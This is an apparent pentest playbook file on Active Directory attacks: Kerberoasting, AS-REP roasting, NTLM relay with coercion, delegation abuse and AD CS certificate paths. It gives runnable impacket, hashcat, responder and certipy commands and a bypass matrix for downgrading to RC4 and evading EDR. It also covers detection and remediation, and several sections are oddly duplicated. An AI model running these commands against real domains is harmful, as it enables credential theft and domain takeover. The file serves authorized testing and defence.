---
name: kerberos-ntlm
category: vulnerabilities
aliases: ["kerberos", "ntlm_relay", "kerberoasting", "asrep_roasting"]
description: Kerberos ticket abuse, NTLM relay, coercion, and delegation in Active Directory
depends_on: []
---

# Kerberos and NTLM

Active Directory authentication runs on Kerberos and, for legacy paths, NTLM.
The bugs are protocol-level: a service ticket encrypted with a weak password,
an AS-REP for an account with pre-authentication disabled, an NTLM
authentication relayed to another service, or a delegation right that lets a
service impersonate a user. The target is the domain, not a web page.

## When This Applies

Use this file when any of these are true:

- The target is an Active Directory domain.
- Ports 88 (Kerberos), 389/636 (LDAP), 445 (SMB), or 135 (RPC) are reachable.
- The engagement includes internal network or AD testing.
- An application uses Windows Integrated Authentication.
- A service account has an SPN.
- A certificate service (AD CS) is present.
- A host has unconstrained delegation.

## Mechanics and Parser Model

Kerberos:

- The client authenticates to the KDC and receives a TGT.
- The client presents the TGT to get a service ticket (TGS) for an SPN.
- The service decrypts the TGS with its account key.
- A TGS is encrypted with the service account's password hash; a weak
  password can be cracked offline (Kerberoasting).
- An AS-REP is returned before pre-authentication for accounts with
  `DONT_REQ_PREAUTH`; it can be cracked offline (AS-REP roasting).

NTLM:

- A challenge-response protocol; the server sends a challenge, the client
  returns a response derived from the password hash.
- NTLM can be relayed: the attacker accepts an authentication from a victim
  and forwards it to another service.
- SMB signing, LDAP signing, and Extended Protection for Authentication (EPA)
  block relay.
- Coercion (PetitPotam, PrinterBug, DFSCoerce) makes a victim authenticate to
  the attacker.

Delegation:

- Unconstrained: a service can impersonate any user to any service.
- Constrained: a service can impersonate to specific SPNs.
- Resource-based constrained delegation (RBCD): the target decides who may
  impersonate.
- A delegation right is a privilege; abuse it only with authorization.

AD objects to review:

- `userAccountControl` flags: `DONT_REQ_PREAUTH` (4194304),
  `TRUSTED_FOR_DELEGATION` (524288), `NOT_DELEGATED` (1048576).
- `servicePrincipalName` on user and computer accounts.
- `msDS-AllowedToActOnBehalfOfOtherIdentity` (RBCD).
- `msDS-AllowedToDelegateTo` (constrained delegation).
- `memberOf` for privileged groups.
- AD CS templates with `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (ESC1).
- GPOs that set SMB signing or LDAP signing.

A quick LDAP query gives the map. A single weak service account can be enough
for a chain.

Relay conditions: the victim must authenticate, the attacker must be able to
forward the authentication, and the target must not require signing or EPA.
All three must hold. A missing signing flag is not enough if no coercion
exists.

Kerberos encryption matters. RC4 (etype 23) tickets are faster to crack than
AES (etype 17/18). A modern account may still accept RC4 for compatibility; a
ticket with RC4 is the easier target. Request the etype the account supports.

Relay targets: SMB, LDAP, HTTP, MSSQL, and WinRM. Each has its own signing
and EPA posture. A host without SMB signing may still require EPA for HTTP; a
DC without LDAP signing is a high-value relay target.

AD CS is the shortest path to domain admin in many domains. A template that
allows the requester to supply the subject (ESC1), a web enrollment endpoint
without EPA (ESC8), or a misconfigured certificate authority can issue a
certificate for a privileged user.

## Target Signals

- The domain name in a DNS suffix or an LDAP response.
- Port 88 open; `kinit` or `nmap -p88` responds.
- LDAP anonymous bind or a null session.
- SMB signing not required.
- An SPN list from LDAP.
- Accounts with `DONT_REQ_PREAUTH`.
- An AD CS web enrollment endpoint.

## Probes

Use an authorized test domain and a low-privilege account. Do not run
destructive coercion against production.

| Probe | Command | Control | What it proves |
| --- | --- | --- | --- |
| Domain info | `nltest /dsgetdc:domain` | none | The DC and domain |
| LDAP | `ldapsearch -x -H ldap://dc` | auth bind | Anonymous LDAP |
| SPN list | LDAP query for `servicePrincipalName` | none | Kerberoastable accounts |
| Kerberoast | request a TGS for an SPN | a normal TGS | The ticket is crackable |
| AS-REP | request an AS-REP for a no-preauth user | a normal user | The hash is crackable |
| SMB signing | `nmap --script smb2-security-mode` | signing required | Relay is possible |
| Relay | `ntlmrelayx` to a target | signed target | The relay succeeds |
| Coercion | `PetitPotam` to a test host | no coercion | The host authenticates |
| Delegation | query `TRUSTED_FOR_DELEGATION` | none | A delegation right exists |
| RBCD | write `msDS-AllowedToActOnBehalf` | no write | The target is writable |

Do not crack a production hash beyond a small dictionary; the proof is the
weak password, not a full dump.

## Payload Variants

```bash
# Kerberoasting
impacket-GetUserSPNs domain/user:pass -dc-ip dc -request

# AS-REP roasting
impacket-GetNPUsers domain/ -usersfile users.txt -dc-ip dc -format hashcat

# Crack
hashcat -m 13100 kerberoast.txt rockyou.txt
hashcat -m 18200 asrep.txt rockyou.txt

# SMB signing check
nmap -p445 --script smb2-security-mode target

# Relay
impacket-ntlmrelayx -t smb://target -smb2support

# Coercion (authorized lab)
PetitPotam.py attacker target
```

```text
# LDAP filter for kerberoastable users
(&(objectClass=user)(servicePrincipalName=*)(!(objectClass=computer)))

# LDAP filter for AS-REP
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
```

## Deployment Matrix

| Control | Default | Practical difference |
| --- | --- | --- |
| Kerberos pre-auth | Required | No-preauth accounts are roastable |
| Service account password | Often weak | Kerberoast succeeds |
| SMB signing | Not required on many hosts | Relay works |
| LDAP signing | Not required on many DCs | Relay works |
| EPA | Off on many services | Relay works |
| Unconstrained delegation | Rare but present | Full impersonation |
| AD CS | Web enrollment | ESC1-ESC8 paths |

## Proof Minimum

A triager accepts this class only with:

1. The domain, the DC, and the account used.
2. The ticket or the challenge-response captured.
3. The cracked password or the relayed authentication.
4. The service or host reached with the new identity.
5. A control that fails without the weakness.
6. Authorization for coercion or relay; stop at the first proof.

A ticket hash is a lead; a cracked password or a relayed session is proof.

Test plan:

1. Identify the domain and the DC.
2. Query SPNs and no-preauth accounts.
3. Request one TGS or AS-REP; crack a small dictionary.
4. Check SMB and LDAP signing.
5. Test one relay or coercion in a lab.
6. Stop at the first proof.

## False-Positive Traps

- **AES-only accounts.** A Kerberoast ticket encrypted with AES is much
  harder to crack; a weak RC4 ticket is the finding.
- **Long random passwords.** A service account with a 40-character random
  password is not crackable.
- **Signing enforced.** SMB or LDAP signing blocks relay.
- **EPA enforced.** Extended Protection blocks relay to HTTP.
- **Honeypot.** A decoy SPN or a canary account.
- **No coercion.** A host that does not authenticate to the attacker.

## Impact Ceiling

This class reaches:

- Service account takeover through a cracked ticket.
- User takeover through a relayed NTLM authentication.
- Domain admin through delegation or AD CS.
- Lateral movement across hosts.
- Persistence through a compromised service account.

It is often the highest-severity internal finding; the domain is the ceiling.

Severity depends on the account. A low-privilege service account is medium; a
service account with local admin is high; a domain admin or a DC is critical.

A relay to a DC is critical; a relay to a workstation is lower. State the
target and the new access.

A cracked service account may be reused on many hosts; check the local admin
groups before claiming domain-wide impact.

A relayed authentication is a session, not a password; it lasts as long as
the session. State the target and the action.

A certificate for a domain admin is persistence; the private key can be used
until the certificate expires or is revoked.

## Chains

- **Kerberoast -> service account -> lateral.** Crack the ticket, then use
  the account on other hosts.
- **AS-REP -> user -> mailbox.** Crack the hash, then read mail.
- **Relay -> SMB -> admin.** Relay a coerced authentication to a host without
  signing.
- **AD CS -> certificate -> domain admin.** Esc1 or ESC8 grants a certificate
  for a privileged user.
- **Unconstrained delegation -> domain admin.** Coerce a DC, capture the TGT.

## Disclosed Anchors

- CWE-522: Insufficiently Protected Credentials.
- CWE-269: Improper Privilege Management.
- MITRE ATT&CK: T1558 (Steal or Forge Kerberos Tickets), T1557 (Adversary-in-
  the-Middle), T1187 (Forced Authentication).
- Microsoft guidance: SMB/LDAP signing, EPA, and delegation hardening.

No public program report with a verifiable id was available when this file was
written. The probes and proof patterns are practitioner experience.

## Failure Modes

- **AES-only.** The ticket is not crackable with a small dictionary.
- **No coercion.** The victim never authenticates to the attacker.
- **Tier-0 isolation.** The target rejects a relayed auth from a lower tier.
- **Template hardened.** The CA requires manager approval and a constrained
  subject.
- **No web enrollment.** The AD CS HTTP endpoint is disabled.
- **LDAP signing.** The DC requires signing on every bind.
- **Managed gMSA.** The service password rotates and is long.
- **Tier-0 only.** Domain admin credentials are used only on Tier-0 hosts.
- **Signing.** SMB or LDAP signing blocks relay.
- **EPA.** The service rejects the relayed auth.
- **No coercion.** The victim does not authenticate.
- **Honeypot.** The account is a decoy.
- **Scope.** The program excludes internal AD testing.
- **No SPN.** No kerberoastable account exists.
- **Managed service account.** gMSA rotates the password automatically.
- **Signing enforced.** SMB or LDAP signing blocks the relay.
- **EPA enforced.** The HTTP target rejects the relay.
- **AES-only.** The ticket is not crackable with a small dictionary.
- **No coercion.** The victim never authenticates to the attacker.
- **Tier-0 isolation.** The target rejects a relayed auth from a lower tier.
- **Template hardened.** The CA requires manager approval and a constrained
  subject.
- **No web enrollment.** The AD CS HTTP endpoint is disabled.
- **LDAP signing.** The DC requires signing on every bind.
- **Managed gMSA.** The service password rotates and is long.
- **Tier-0 only.** Domain admin credentials are used only on Tier-0 hosts.

## When Not to Use

- The target is not an AD domain.
- The program excludes internal network testing.
- The only account is a test account with no rights.
- The domain enforces AES, signing, and EPA, and no delegation exists.
- The test would require coercing a production DC.

## Tooling Details

```bash
# Enumeration
nmap -p88,389,445,135 dc
ldapsearch -x -H ldap://dc -b "dc=domain,dc=com" "(servicePrincipalName=*)"

# Kerberoast and AS-REP
impacket-GetUserSPNs domain/user:pass -dc-ip dc -request
impacket-GetNPUsers domain/ -usersfile users.txt -dc-ip dc

# Relay
responder -I eth0 -wv
impacket-ntlmrelayx -t smb://target -smb2support

# AD CS
certipy find -u user@domain -p pass -dc-ip dc
```

Use a lab domain. A production DC coercion can cause an outage.

## Detection Engineering

- A TGS request for many SPNs from one user.
- An AS-REP request for a user who normally uses pre-auth.
- NTLM auth to a host the user never accessed.
- A certificate request with a supplied subject.
- A service account login from a new host.
- A coercion attempt in the RPC logs.
- A TGS request with an RC4 encryption type for a modern account.
- A relayed authentication from a workstation to a server.
- An RC4 ticket request for an account that normally uses AES.
- An LDAP bind from a workstation to a DC at an unusual time.
- A certificate request with a supplied SAN or subject.

```bash
# Impacket
pip install impacket
impacket-GetUserSPNs domain/user:pass -dc-ip dc -request
impacket-GetNPUsers domain/ -usersfile users.txt -dc-ip dc

# Certipy
certipy find -u user@domain -p pass -dc-ip dc
certipy relay -target http://ca

# Responder + ntlmrelayx
responder -I eth0
impacket-ntlmrelayx -t smb://target -smb2support
```

Build a lab domain with a weak service account, a no-preauth user, and a host
without signing. Test each path in isolation.

## Detection Engineering

- A burst of TGS requests for many SPNs (Kerberoasting).
- AS-REP requests for accounts that do not normally use them.
- NTLM authentication to an unexpected host.
- A coerced authentication from a DC or a server.
- A certificate request for a privileged user.
- A service account login from a new host.

## Remediation

- Use long random passwords for service accounts; prefer gMSAs.
- Require Kerberos pre-authentication.
- Enforce SMB and LDAP signing and EPA.
- Remove unconstrained delegation; audit constrained and RBCD.
- Harden AD CS templates and enrollment.
- Monitor for Kerberoasting and relay patterns.
- Use gMSAs for service accounts.
- Tier admin accounts; do not reuse them on workstations.
- Require EPA on all web services that accept Windows auth.
- Remove unconstrained delegation from all but a few Tier-0 hosts.

## Case Shapes

- **Kerberoast.** A service account with an SPN and a weak password; the TGS
  cracks in minutes.
- **AS-REP.** A user with pre-auth disabled; the hash cracks offline.
- **Relay.** A host without SMB signing; a coerced authentication relays to
  it.
- **AD CS.** A template allows a low-privilege user to request a certificate
  for a domain admin.
- **Delegation.** A web server has unconstrained delegation; a coerced DC
  yields a TGT.
- **RBCD.** A computer account can write its own RBCD; a low-privilege user
  becomes admin on the target.
- **ESC8.** A relay to the AD CS HTTP endpoint issues a certificate for a
  privileged user.

## Bypass Matrix

| Control | Bypass | Note |
| --- | --- | --- |
| AES-only | Request RC4 if the account supports it | Downgrade |
| SMB signing | Relay to LDAP or HTTP | Different service |
| EPA | Relay to a service without EPA | Check each target |
| No coercion | Use another coercion primitive | Patch-dependent |
| EDR | Low-and-slow ticket requests | Blending |

## Operator Checklist

1. Identify the domain and the DC.
2. Check LDAP, SMB signing, and SPNs.
3. Request one TGS or AS-REP; crack a small dictionary.
4. Check relay targets and signing.
5. Record the account, ticket, and new access.
6. Stop at the first proof; do not dump the domain.
7. Record the ticket or the relay and the new access.
8. Check signing and EPA on the target.
9. Check the account's local admin rights.
10. Check the relay target's signing and EPA.
11. Check AD CS templates and enrollment endpoints.
12. Record the domain and the DC.
